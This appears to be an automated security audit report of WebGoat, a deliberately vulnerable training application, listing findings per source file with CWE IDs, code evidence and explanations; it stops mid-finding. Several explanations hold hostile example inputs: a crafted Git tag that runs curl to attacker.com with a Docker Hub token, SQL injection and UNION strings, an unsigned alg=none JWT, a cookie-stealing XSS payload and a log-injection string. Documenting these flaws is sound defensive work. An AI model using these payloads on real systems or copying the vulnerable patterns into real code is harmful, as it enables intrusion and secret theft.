
## .github/workflows/build.yml



## .github/workflows/release.yml

### [HIGH] OS Command Injection via unsanitized `github.ref_name` in `run` steps
- **File**: `.github/workflows/release.yml:25-30`
- **CWE**: CWE-78
- **Evidence**:
```
echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The workflow interpolates `github.ref_name` (the tag name that triggered the workflow) directly into `run` shell commands without quoting or sanitization. Git tag names may contain shell metacharacters such as `"`, `;`, `$()`, and backticks (spaces are forbidden, but `$IFS` or command substitution can be used as separators). An attacker who can push a tag to the repository (e.g., a compromised maintainer account, or any user with Write/Maintain permission) can craft a tag like `v1.0";$(curl https://attacker.com/steal?token=$DOCKERHUB_TOKEN);#`. When the workflow runs, the injected command executes in the CI runner with access to all secrets (`DOCKERHUB_TOKEN`, `GITHUB_TOKEN`), allowing secret exfiltration, tampering with release artifacts, or lateral movement into the Docker Hub account and repository.

### [LOW] Mutable third-party action tags (supply chain risk)
- **File**: `.github/workflows/release.yml:16,37,47,52,55,61,113,121`
- **CWE**: CWE-494
- **Evidence**:
```
- uses: actions/checkout@v7
- uses: softprops/action-gh-release@v3
- uses: docker/setup-qemu-action@v4.2.0
- uses: docker/setup-buildx-action@v4
- uses: docker/login-action@v4.7.0
- uses: docker/build-push-action@v7.3.0
- uses: devops-infra/action-commit-push@v1.5.0
- uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: The workflow references all third-party actions using mutable major-version tags (e.g., `@v7`, `@v3`) rather than immutable commit SHAs. If any of these action repositories is compromised, or if the tag is retargeted to a malicious commit, the workflow will automatically execute the attacker-controlled code in the CI environment. This can lead to arbitrary code execution, secret theft, and modification of release or Docker images. Pinning actions to full commit SHAs is the recommended mitigation.

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [CRITICAL] Vulnerable XStream dependency enables unauthenticated RCE
- **File**: `pom.xml:112`
- **CWE**: CWE-502
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
</dependency>
```
- **Explanation**: XStream 1.4.5 is pinned and declared as a runtime dependency. This version is affected by multiple unauthenticated remote code execution vulnerabilities (e.g., CVE-2013-7285, CVE-2020-26217) via deserialization of crafted XML. An attacker can submit malicious XML to endpoints that deserialize with XStream and execute arbitrary system commands.

### [HIGH] Vulnerable JJWT dependency allows JWT signature bypass
- **File**: `pom.xml:80`
- **CWE**: CWE-347
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
</dependency>
```
- **Explanation**: jjwt 0.9.1 is an outdated JWT library with known algorithm-confusion/signature-bypass issues (e.g., CVE-2019-20004). An attacker can forge a valid JWT by exploiting the weak key/algorithm handling, bypassing authentication and authorization in any code using this library to verify tokens.

### [LOW] TLS disabled by default
- **File**: `pom.xml:105`
- **CWE**: CWE-319
- **Evidence**:
```
<webgoat.sslenabled>false</webgoat.sslenabled>
```
- **Explanation**: The default configuration disables TLS, so the application serves login and session traffic over plaintext HTTP. A network attacker can sniff credentials and session cookies. Deployments should set `webgoat.sslenabled=true` and enforce HTTPS.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization leading to OS command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
  // unserialize data so taskName and taskAction are available
  stream.defaultReadObject();

  // do something with the data
  log.info("restoring task: {}", taskName);
  log.info("restoring time: {}", requestedExecutionTime);

  if (requestedExecutionTime != null
      && (requestedExecutionTime.isBefore(LocalDateTime.now().minusMinutes(10))
          || requestedExecutionTime.isAfter(LocalDateTime.now()))) {
    // do nothing is the time is not within 10 minutes after the object has been created
    log.debug(this.toString());
    throw new IllegalArgumentException("outdated");
  }

  // condition is here to prevent you from destroying the goat altogether
  if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
      && taskAction.length() < 22) {
    log.info("about to execute: {}", taskAction);
    try {
      Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The `readObject` method is invoked automatically whenever a `VulnerableTaskHolder` object is deserialized. It reads the attacker-controlled `taskAction` field from the serialized byte stream and passes it directly to `Runtime.getRuntime().exec()` after only a weak prefix and length check. An attacker who can supply a malicious serialized object can set `taskAction` to values such as `ping -c 1 <attacker-ip>` or `sleep 1000`, causing the server to execute commands during deserialization. This is a classic deserialization gadget and results in command execution or denial of service when untrusted serialized data is processed.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java



## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306
- **Evidence**:
```
"/actuator/**")
.permitAll()
```
- **Explanation**: Spring Boot Actuator endpoints are publicly accessible without authentication. If actuator endpoints such as `/actuator/env`, `/actuator/heapdump`, `/actuator/mappings`, or `/actuator/threaddump` are enabled, an unauthenticated attacker can read configuration properties, secrets, heap dumps, and internal application details. This can lead to credential disclosure and further compromise.

### [HIGH] Passwords handled with NoOpPasswordEncoder (plaintext)
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-256
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing or encryption, so passwords are stored and compared in plaintext. Anyone with access to the user store, database dump, logs, or backup can recover all credentials. A strong adaptive password hasher such as BCrypt must be used instead.

### [MEDIUM] CSRF protection disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: Cross-Site Request Forgery protection is disabled for the whole application. Because the application uses cookie-based session authentication, an attacker can trick an authenticated user into submitting forged state-changing requests (for example, changing profile data or submitting lesson answers) from a malicious page. The browser automatically includes the victim’s session cookie, and the server cannot distinguish the forged request from a legitimate one.

### [MEDIUM] Security headers disabled globally
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-1021
- **Evidence**:
```
.headers(headers -> headers.disable())
```
- **Explanation**: All Spring Security response headers, including `X-Frame-Options`, `Content-Security-Policy`, `X-Content-Type-Options`, and `Referrer-Policy`, are disabled. This allows clickjacking and UI redressing attacks, making it easier for an attacker to overlay transparent iframes on authenticated application pages. Combined with the disabled CSRF protection, this significantly increases the risk of client-side attacks.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Missing authorization on DELETE /mail allows global mailbox deletion
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67`
- **CWE**: CWE-862
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
    mailboxRepository.deleteAll();
}
```
- **Explanation**: The handler has no authentication or authorization check and calls `deleteAll()` on the repository, removing every user's mailbox entries. Any unauthenticated caller (or any authenticated user, depending on the global security configuration) can issue `DELETE /mail` and wipe all mailbox data. This is a broken access control flaw.

### [HIGH] Broken access control on POST /mail allows writing to arbitrary mailboxes
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58`
- **CWE**: CWE-862
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
    email.setTime(LocalDateTime.now());
    mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint accepts a client-supplied `Email` object and persists it without verifying that the caller is allowed to send to the specified `recipient` or modify the given email. An attacker can create spoofed mailbox entries for any user, and if the `Email` entity exposes an `id` field, can set it to an existing id to overwrite arbitrary messages. This enables phishing, mailbox tampering, and potentially stored XSS if the mailbox view renders the contents without escaping.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [CRITICAL] Unverified password change allows account takeover
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:44-48`
- **CWE**: CWE-620
- **Evidence**:
```
    var userAlreadyExists = userRepository.existsByUsername(username);
    var webGoatUser = userRepository.save(new WebGoatUser(username, password));

    if (!userAlreadyExists) {
```
- **Explanation**: `WebGoatUser` uses `username` as its JPA identity, so `userRepository.save()` performs an update when the username already exists. The `userAlreadyExists` flag only controls tracker/lesson/email initialization; it does not prevent the password from being overwritten. An unauthenticated attacker can call `addUser` with a victim's username and a password of their choice, then log in as that user. This results in full account takeover.

### [CRITICAL] SQL injection in per-user schema creation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```
    jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a SQL statement without escaping or validation. A user registering with a username containing a double quote or semicolon can break out of the quoted identifier and execute attacker-controlled SQL. Because the statement runs with DBA privileges, this can lead to arbitrary SQL execution, data loss, or privilege escalation.

### [MEDIUM] Plaintext password storage
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
```
- **Explanation**: The new password is stored exactly as provided, and the code comment confirms WebGoat uses `NoOpPasswordEncoder`. The same plaintext storage occurs in `addUser` when creating users. Anyone who obtains read access to the database (for example through the SQL injection above) recovers all passwords in plaintext, which can then be used against other systems.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Authentication bypass in security-question verification
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57`
- **CWE**: CWE-287
- **Evidence**:
```java
public boolean verifyAccount(Integer userId, HashMap<String, String> submittedQuestions) {
  // short circuit if no questions are submitted
  if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion0")
      && !submittedQuestions
          .get("secQuestion0")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
    return false;
  }

  if (submittedQuestions.containsKey("secQuestion1")
      && !submittedQuestions
          .get("secQuestion1")
          .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
    return false;
  }

  // else
  return true;
}
```
- **Explanation**: The method only rejects the request if a submitted known security question contains a wrong answer. It never requires both `secQuestion0` and `secQuestion1` to be present, and it never checks that the submitted questions correspond to the supplied `userId`. Because the size check only enforces that exactly two entries are submitted, an attacker can pass arbitrary key/value pairs (e.g. `{"foo":"bar", "baz":"qux"}`) and the method returns `true`. This completely bypasses the security-question verification and would allow an attacker to verify/access any account without knowing the correct answers.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query via `password_login` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
        PreparedStatement statement =
            connection.prepareStatement(
                "select password from challenge_users where userid = '"
                    + username_login
                    + "' and password = '"
                    + password_login
                    + "'");
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query is constructed by concatenating user-controlled input directly into the SQL string before preparing it, so no parameterization actually occurs. The `username_login` is constrained to `"Larry"`, but `password_login` is fully attacker-controlled and is concatenated into the SQL query. An attacker can submit a request such as `POST /challenge/5` with `username_login=Larry&password_login=' OR '1'='1` to bypass the password check and authenticate as Larry. The same injection can be used to extract arbitrary data from the `challenge_users` table or, depending on the database permissions, read/write other data or execute database functions. This is a classic SQL injection vulnerability with authentication bypass and potential data exfiltration impact.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java



## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Use of broken MD5 hash for password hashing
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint hashes a password from a small hardcoded list with raw, unsalted MD5 and returns the digest. MD5 is cryptographically broken and fast to brute-force; with only five possible plaintexts, an attacker can recover the secret instantly. The same weakness applies to the `getHash` helper (lines 83-87) used for SHA-256, which also lacks a salt. If this pattern is used for password storage, it allows offline dictionary/rainbow-table attacks and credential compromise.

### [MEDIUM] Hardcoded secrets in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The challenge secrets are embedded in the source code. Anyone with source or class-file access can read them and trivially solve the assignment. If these values were reused as real credentials, they would be immediately compromised. Hardcoded secrets should be replaced with per-user random values or managed securely.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java



## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization Leading to Remote Code Execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
```
- **Explanation**: The `token` request parameter is Base64-decoded and passed directly to `ObjectInputStream.readObject()` without any serialization filter, allowlist, or class validation before deserialization. An attacker can submit a crafted serialized Java object whose `readObject()`/`readResolve()`/gadget chain executes arbitrary code on the server. The type check after deserialization (`instanceof VulnerableTaskHolder`) is far too late to prevent exploitation. This is a classic unauthenticated RCE vulnerability via Java native deserialization.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable Session Identifiers Allow Session Hijacking
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330
- **Evidence**:
```
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session IDs are generated as a monotonically increasing `long` combined with a millisecond timestamp, seeded by the non-cryptographic `java.util.Random`. An attacker who observes one or two issued IDs can predict future IDs and submit them as the `authentication.id`. The `authenticate()` method marks any ID found in `sessions` as authenticated (`authentication.setAuthenticated(true)`), and `authorizedUserAutoLogin()` periodically inserts valid IDs into that queue, giving the attacker a pool of guessable valid session IDs. This enables session hijacking and authentication bypass.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference (IDOR) allows unauthorized profile modification
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    // let's get this started ...
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The endpoint trusts both the `userId` path variable and the `userId` field in the JSON request body. It only checks that the submitted `userId` differs from the authenticated user’s ID, but never verifies that the authenticated user is authorized to modify the profile identified by `userId`. An attacker can send a `PUT` request to `/IDOR/profile/<victim-id>` with a JSON body containing the victim’s ID, a chosen color, and a privileged role value. This allows unauthorized modification of another user’s profile and potential privilege escalation, which is a classic IDOR/broken access control vulnerability.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Broken Access Control – Insecure Direct Object Reference (IDOR) in profile view
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
@GetMapping(
    path = "/IDOR/profile/{userId}",
    produces = {"application/json"})
@ResponseBody
public AttackResult completed(@PathVariable("userId") String userId) {
  ...
  if (userId != null && !userId.equals(authUserId)) {
    // on the right track
    UserProfile requestedProfile = new UserProfile(userId);
    // secure code would ensure there was a horizontal access control check prior to dishing up
    // the requested profile
    if (requestedProfile.getUserId() != null
        && requestedProfile.getUserId().equals("2342388")) {
      return success(this)
          .feedback("idor.view.profile.success")
          .output(requestedProfile.profileToMap().toString())
          .build();
```
- **Explanation**: The endpoint trusts the `userId` path variable supplied by the caller and returns another user's profile without verifying that the authenticated user is authorized to access that profile. The only check performed is that the requested ID differs from the current user's own ID, which is not an authorization control. An authenticated attacker can simply change the `userId` path parameter to a victim's identifier (e.g., `2342388`) and receive the victim's profile data. This is a classic horizontal privilege escalation / IDOR vulnerability leading to unauthorized disclosure of personal information.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded JWT signing key and login password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-321 / CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HMAC secret used to sign and verify JWTs is embedded in the source code. Anyone who can read the source or extract the class can forge valid JWTs for any user (e.g., `user=Tom`), completely bypassing authentication. The login password is also hardcoded, allowing direct authentication as Jerry. Impact: full authentication bypass and privilege escalation.

### [HIGH] JWT signature verification bypass via `alg=none`
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91-96`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
  }
```
- **Explanation**: The application accepts a JWT whose header declares `alg=none` and has no signature. With the vulnerable jjwt version used by this lesson, `Jwts.parser().setSigningKey(...)` does not reject unsigned `alg=none` tokens. An attacker can craft a token such as `{"alg":"none","typ":"JWT"}.{"user":"Tom"}.` and pass the `checkout` authorization check. The same parser is used in `newToken`, allowing forged expired tokens to be refreshed. Impact: authentication bypass as any user.

### [MEDIUM] Refresh tokens are not bound to a user and never expire
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:47,76-77,129-133`
- **CWE**: CWE-284
- **Evidence**:
```
private static final List<String> validRefreshTokens = new ArrayList<>();
...
String refreshToken = RandomStringUtils.randomAlphabetic(20);
validRefreshTokens.add(refreshToken);
...
} else if (validRefreshTokens.contains(refreshToken)) {
  validRefreshTokens.remove(refreshToken);
  return ok(createNewTokens(user));
}
```
- **Explanation**: `validRefreshTokens` is a global list of random strings with no association to the user for whom the refresh token was issued. The `newToken` handler takes the username from the presented access token and accepts any refresh token present in the global list. A refresh token stolen from one user can therefore be combined with another user's expired access token to mint tokens for that other user. Additionally, refresh tokens are stored indefinitely with no expiry, so a leaked token remains usable until first use. Impact: privilege escalation and session hijacking.

### [LOW] Access tokens are created without an expiration claim
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:69-74`
- **CWE**: CWE-613
- **Evidence**:
```
String token =
    Jwts.builder()
        .setIssuedAt(new Date(System.currentTimeMillis() + TimeUnit.DAYS.toDays(10)))
        .setClaims(claims)
        .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
        .compact();
```
- **Explanation**: The JWT builder sets `iat` to a date 10 days in the future and never sets `exp`. The resulting access token has no expiration, so a stolen token remains valid indefinitely. Because `setClaims` is called after `setIssuedAt`, even the intended `iat` claim is likely overwritten. Impact: long-lived bearer tokens increase the impact of token theft and session hijacking.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java

### [HIGH] Hardcoded JWT signing secret allows token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTSecretKeyEndpoint.java:34-38`
- **CWE**: CWE-321
- **Evidence**:
```
    public static final String[] SECRETS = {
      "victory", "business", "available", "shipping", "washington"
    };
    public static final String JWT_SECRET =
        TextCodec.BASE64.encode(SECRETS[new Random().nextInt(SECRETS.length)]);
```
- **Explanation**: The HMAC key used to sign and verify JWTs is derived from a small, hardcoded list of dictionary words and then base64-encoded. Because the source code is public and the wordlist is trivially brute-forceable, an attacker can compute the exact `JWT_SECRET`. With this key, they can forge a valid JWT containing the required claims and `username=WebGoat`, then submit it to `/JWT/secret` to bypass the authentication check. The use of `new Random()` adds no real security because the secret is still chosen from a known static list. In a production application, this would allow complete authentication bypass.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java

### [CRITICAL] Hardcoded JWT signing key enables token forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:56`
- **CWE**: CWE-321
- **Evidence**:
```
public static final String JWT_PASSWORD = TextCodec.BASE64.encode("victory");
```
- **Explanation**: The JWT signing secret is hardcoded and derived from the predictable word `"victory"`. An attacker can reconstruct the key, forge a JWT containing `admin=true` and a valid `user`, and use it in the `access_token` cookie. This bypasses authentication and authorization in `getVotes`, `vote`, and especially `resetVotes`, where the `admin` claim is trusted.

### [HIGH] Unauthenticated login endpoint issues valid tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:110`
- **CWE**: CWE-287
- **Evidence**:
```
@GetMapping("/JWT/votings/login")
public void login(@RequestParam("user") String user, HttpServletResponse response) {
  if (validUsers.contains(user)) {
    Claims claims = Jwts.claims().setIssuedAt(Date.from(Instant.now().plus(Duration.ofDays(10))));
    claims.put("admin", "false");
    claims.put("user", user);
    String token =
        Jwts.builder()
            .setClaims(claims)
            .signWith(io.jsonwebtoken.SignatureAlgorithm.HS512, JWT_PASSWORD)
            .compact();
    Cookie cookie = new Cookie("access_token", token);
    response.addCookie(cookie);
```
- **Explanation**: The login endpoint does not require any password or other proof of identity. Any caller can request `/JWT/votings/login?user=Tom` and receive a valid signed JWT. The `validUsers.contains(user)` check is also a substring check, so values such as `Tom` or even an empty string are accepted. This is a broken authentication flaw.

### [LOW] JWT authentication cookie lacks HttpOnly and Secure flags
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTVotesEndpoint.java:120`
- **CWE**: CWE-1004
- **Evidence**:
```
Cookie cookie = new Cookie("access_token", token);
response.addCookie(cookie);
```
- **Explanation**: The `access_token` cookie is created without `HttpOnly`, `Secure`, or `SameSite` attributes. It is therefore readable by JavaScript and can be exfiltrated if any XSS exists, and it may be transmitted over plaintext HTTP. This weakens protection of the JWT session token.

## src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java

### [HIGH] SQL Injection in JWT `kid` header allows forging tokens
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/claimmisuse/JWTHeaderKIDEndpoint.java:76`
- **CWE**: CWE-89
- **Evidence**:
```java
final String kid = (String) header.get("kid");
try (var connection = dataSource.getConnection()) {
  ResultSet rs =
      connection
          .createStatement()
          .executeQuery(
              "SELECT key FROM jwt_keys WHERE id = '" + kid + "'");
```
- **Explanation**: The `kid` value from the attacker-controlled JWT header is concatenated directly into a SQL query. An attacker can craft a JWT whose header contains a malicious `kid` such as `' UNION SELECT 'c2VjcmV0' --` or `' OR '1'='1`, causing the query to return a base64-encoded signing key chosen by the attacker. The resolver then uses that key to verify the JWT, allowing the attacker to sign a forged token with `username=Tom` and bypass the intended access control. The same injection can be abused to probe or extract database contents depending on the database user's privileges and observable error behavior.

## src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java

### [HIGH] Sensitive credential written to application logs
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogBleedingTask.java:31-33`
- **CWE**: CWE-532
- **Evidence**:
```java
    this.password = UUID.randomUUID().toString();
    log.info(
        "Password for Admin: {}",
        Base64.getEncoder().encodeToString(password.getBytes(StandardCharsets.UTF_8)));
```
- **Explanation**: The randomly generated admin password is immediately written to the application log in base64-encoded form. Any attacker or low-privileged user who can read log files, log aggregation systems, or monitoring dashboards can decode the value and obtain the valid `Admin` password. They can then call `POST /LogSpoofing/log-bleeding` with `username=Admin` and the decoded password to bypass the authentication check and complete the assignment. Logging credentials, even encoded, is a sensitive data exposure that should be avoided.

## src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java

### [MEDIUM] Reflected Cross-Site Scripting via unsanitized username in assignment output
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:32`
- **CWE**: CWE-79
- **Evidence**:
```
username = username.replace("\n", "<br/>");
if (username.contains("<p>") || username.contains("<div>")) {
    return failed(this).output("Try to think of something simple ").build();
}
if (username.indexOf("<br/>") < username.indexOf("admin")) {
    return success(this).output(username).build();
}
```
- **Explanation**: The `username` request parameter is reflected in `AttackResult.output` without HTML encoding. The blacklist only rejects `<p>` and `<div>`, so an attacker can submit `username=<script>alert(document.cookie)</script>admin`. Since no `\n` is present, `indexOf("<br/>")` is `-1` and `indexOf("admin")` is `>= 0`, so the success condition is met and the raw script is returned. If the WebGoat UI renders `output` as HTML, this executes in the victim's browser, enabling session hijacking or UI redressing.

### [MEDIUM] Log injection via incomplete newline sanitization (carriage return not removed)
- **File**: `src/main/java/org/owasp/webgoat/lessons/logging/LogSpoofingTask.java:27`
- **CWE**: CWE-117
- **Evidence**:
```
username = username.replace("\n", "<br/>");
...
return success(this).output(username).build();
```
- **Explanation**: The code attempts to prevent log spoofing by replacing `\n` with `<br/>`, but it does not remove or encode `\r` or other control characters. A request with `username=admin\r[INFO] Authentication succeeded for admin` passes the `admin` check and leaves the carriage return intact. If the returned value is written to a log, the CR can be interpreted as a line break by terminal emulators or legacy log viewers, allowing an attacker to inject fake log entries or obscure real ones. The replacement should sanitize CR/LF and other log control characters.

## src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java

### [HIGH] Use of a fast, statically salted password hash
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/DisplayUser.java:31-38`
- **CWE**: CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
protected String genUserHash(String username, String password, String passwordSalt)
    throws Exception {
  MessageDigest md = MessageDigest.getInstance("SHA-256");
  // salting is good, but static & too predictable ... short too for a salt
  String salted = password + passwordSalt + username;
  // md.update(salted.getBytes("UTF-8")); // Change this to "UTF-16" if needed
  byte[] hash = md.digest(salted.getBytes(StandardCharsets.UTF_8));
  return Base64.getEncoder().encodeToString(hash);
}
```
- **Explanation**: The code derives a password hash using a single round of SHA-256 with a static, short, and predictable salt. SHA-256 is designed to be fast, so an attacker who obtains the `userHash` values (e.g., through the exposed `DisplayUser` object, database leakage, or logs) can perform offline dictionary and brute-force attacks at high speed to recover the original passwords. Modern password storage requires a deliberately slow, salted key-derivation function such as PBKDF2, bcrypt, scrypt, or Argon2. This weakness can lead to full account compromise when the hashed passwords are exposed.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java

### [MEDIUM] Hardcoded cryptographic salt
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionAC.java:14-15`
- **CWE**: CWE-760 (Use of a One-Way Hash with a Predictable Salt)
- **Evidence**:
```java
public static final String PASSWORD_SALT_SIMPLE = "DeliberatelyInsecure1234";
public static final String PASSWORD_SALT_ADMIN = "DeliberatelyInsecure1235";
```
- **Explanation**: The password salts are hardcoded, public, and predictable. If these constants are used for hashing user passwords, an attacker who obtains the password database can precompute rainbow tables or brute-force hashes offline without needing to know per-user random salts. This directly weakens password storage and can lead to account compromise. Hardcoded security-relevant constants should be replaced with randomly generated, per-user salts stored securely.

## src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java

### [HIGH] Missing authorization on user creation allows privilege escalation
- **File**: `src/main/java/org/owasp/webgoat/lessons/missingac/MissingFunctionACUsers.java:76-89`
- **CWE**: CWE-862
- **Evidence**:
```java
@PostMapping(
    path = {"access-control/users", "access-control/users-admin-fix"},
    consumes = "application/json",
    produces = "application/json")
@ResponseBody
public User addUser(@RequestBody User newUser) {
  try {
    userRepository.save(newUser);
    return newUser;
  } catch (Exception ex) {
    log.error("Error creating new User", ex);
    return null;
  }
}
```
